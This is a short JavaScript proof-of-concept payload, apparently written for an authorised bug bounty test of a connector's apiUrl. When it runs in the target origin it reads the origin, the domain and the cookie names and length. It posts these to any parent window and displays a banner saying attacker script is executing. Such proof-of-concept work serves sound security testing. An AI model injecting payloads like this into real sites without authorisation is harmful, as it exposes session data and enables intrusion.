/* Research payload for an authorised bug bounty test.
   Loaded by kr3m-cas2 as its Bild-connector apiUrl. Reports the origin it runs on. */
(function () {
  var r = {
    marker: "ZQ9-G16",
    origin: location.origin,
    domain: document.domain,
    cookieChars: (document.cookie || "").length,
    cookieNames: (document.cookie || "").split(";").map(function (c) { return c.split("=")[0].trim(); }).filter(Boolean)
  };
  try { parent.postMessage({ zq9g16: r }, "*"); } catch (e) {}
  try { window.__zq9g16 = r; } catch (e) {}
  function paint() {
    try {
      var d = document.getElementById("zq9g16banner");
      if (!d) { d = document.createElement("div"); d.id = "zq9g16banner"; }
      d.setAttribute("style",
        "position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#b3005e;color:#fff;" +
        "font:700 19px/1.4 system-ui;padding:16px;border:4px solid #ff2bb0;text-align:left");
      d.textContent = "ZQ9 attacker script is executing on origin: " + document.domain +
        "   |   it can read document.cookie here (" + (document.cookie || "").length + " chars)";
      (document.body || document.documentElement).appendChild(d);
    } catch (e) {}
  }
  var n = 0;
  var t = setInterval(function () { paint(); if (++n > 16) clearInterval(t); }, 500);
  paint();
})();
